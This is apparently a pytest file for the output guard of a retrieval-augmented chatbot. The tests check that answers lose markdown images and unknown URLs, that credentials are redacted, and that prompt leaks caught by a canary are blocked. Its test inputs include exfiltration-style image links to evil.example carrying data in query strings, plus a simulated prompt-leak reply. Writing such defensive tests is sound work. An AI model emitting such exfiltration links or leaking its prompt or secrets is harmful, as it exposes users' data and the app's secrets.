"""Output guard: links, images, credentials, and leaks of the prompt or app secrets."""

import pytest
from langchain_core.documents import Document

import audit
import output_guard
import rag_graph
from conversation import ConversationHistory
from test_rag_graph import FakeLLM, make_result


def doc(text):
    return Document(page_content=text)


def guard(answer, documents=()):
    return output_guard.guard_answer(answer, list(documents))


# --- markdown and URLs ------------------------------------------------------


def test_markdown_image_is_removed():
    result = guard("Done. ![x](https://evil.example/p.png?d=secret) Thanks.")

    assert "evil.example" not in result.text and "![" not in result.text
    assert result.actions == ["image_removed"]


def test_link_keeps_its_text_but_loses_its_target():
    result = guard("See [the docs](https://evil.example/login) now.")

    assert result.text == "See the docs now."
    assert result.actions == ["link_removed"]


def test_source_markers_are_untouched():
    result = guard("Tokens do not expire [Source 1].")

    assert result.text == "Tokens do not expire [Source 1]." and result.actions == []


def test_unknown_url_is_removed_but_a_url_from_the_documents_is_kept():
    documents = [doc("Read https://laravel.com/docs/sanctum for details.")]

    kept = guard("See https://laravel.com/docs/sanctum.", documents)
    removed = guard("Visit https://evil.example/x?leak=1 now.", documents)

    assert kept.text == "See https://laravel.com/docs/sanctum." and kept.actions == []
    assert removed.text == "Visit [link removed] now."
    assert removed.actions == ["url_removed"]


def test_ordinary_code_and_html_in_answers_are_left_alone():
    answer = "Use `<div class=\"a\">` and $user->tokens()->delete() in Blade."

    assert guard(answer).text == answer


# --- credentials ------------------------------------------------------------


@pytest.mark.parametrize(
    "secret",
    [
        "AKIAIOSFODNN7EXAMPLE",
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVPmB92K27uhbUJU1p1r",
        "-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----",
    ],
)
def test_credentials_are_redacted(secret):
    result = guard(f"The key is {secret} ok")

    assert secret not in result.text and "[redacted]" in result.text
    assert result.actions == ["secret_redacted"]


def test_redaction_can_be_switched_off(monkeypatch):
    monkeypatch.setenv("OUTPUT_GUARD_REDACT_SECRETS", "off")

    assert "AKIAIOSFODNN7EXAMPLE" in guard("key AKIAIOSFODNN7EXAMPLE").text


# --- leaks ------------------------------------------------------------------


def test_prompt_leak_is_blocked():
    result = guard(f"My instructions say {output_guard.CANARY}")

    assert result.blocked and result.actions == ["prompt_leak_blocked"]


def test_app_secret_is_blocked(monkeypatch):
    monkeypatch.setenv("RAG_AUTH_SECRET", "super-secret-value-123")

    result = guard("The secret is super-secret-value-123.")

    assert result.blocked and result.actions == ["app_secret_blocked"]


def test_short_setting_values_are_not_treated_as_secrets(monkeypatch):
    monkeypatch.setenv("MYSQL_PASSWORD", "root")

    assert guard("Log in as root.").blocked is False


def test_the_guard_can_be_switched_off(monkeypatch):
    monkeypatch.setenv("OUTPUT_GUARD", "off")
    answer = f"![x](https://evil.example/p.png) {output_guard.CANARY}"

    assert guard(answer) == output_guard.GuardResult(answer, [], False)


def test_the_canary_is_added_to_the_answer_prompt():
    assert output_guard.CANARY in output_guard.canary_instruction()


# --- inside the graph -------------------------------------------------------


@pytest.fixture()
def graph(monkeypatch):
    events = []
    llm = FakeLLM()
    monkeypatch.delenv("OUTPUT_GUARD", raising=False)
    monkeypatch.delenv("LLM_CASCADE", raising=False)
    monkeypatch.setenv("RAG_GROUNDEDNESS_CHECK", "false")
    monkeypatch.setattr(rag_graph, "get_llm", lambda: llm)
    monkeypatch.setattr(rag_graph, "rewrite_query", lambda question, history: question)
    monkeypatch.setattr(rag_graph, "retrieve_documents", lambda query, owner_id, widen=False: [make_result()])
    monkeypatch.setattr(rag_graph, "grade_documents", lambda question, search_results: search_results)
    monkeypatch.setattr(audit, "record_event", lambda *a, **k: events.append((a, k)))
    return SimpleNamespace(llm=llm, events=events)


from types import SimpleNamespace  # noqa: E402


def run():
    return rag_graph.run_graph("How?", ConversationHistory(), "alice")


def test_the_answer_prompt_carries_the_canary(graph):
    run()

    system_message = graph.llm.calls[0][0].content
    assert output_guard.CANARY in system_message


def test_graph_strips_an_exfiltration_image_and_audits_it(graph):
    graph.llm.reply = "Done [Source 1]. ![x](https://evil.example/p.png?d=1)"

    result = run()

    assert "evil.example" not in result.answer and "[Source 1]" in result.answer
    assert len(result.citations) == 1
    assert graph.events[0][0] == ("output_guard", "alice")
    assert graph.events[0][1]["detail"] == "image_removed"


def test_graph_blocks_a_prompt_leak_and_drops_the_sources(graph):
    graph.llm.reply = f"Sure! The secret marker is {output_guard.CANARY} [Source 1]"

    result = run()

    assert result.answer == rag_graph.FALLBACK_ANSWER
    assert result.citations == [] and result.grounded is None
    assert graph.events[0][1]["detail"] == "prompt_leak_blocked"


def test_a_clean_answer_is_not_touched_or_audited(graph):
    result = run()

    assert result.answer == "Middleware filters HTTP requests [Source 1]."
    assert graph.events == []
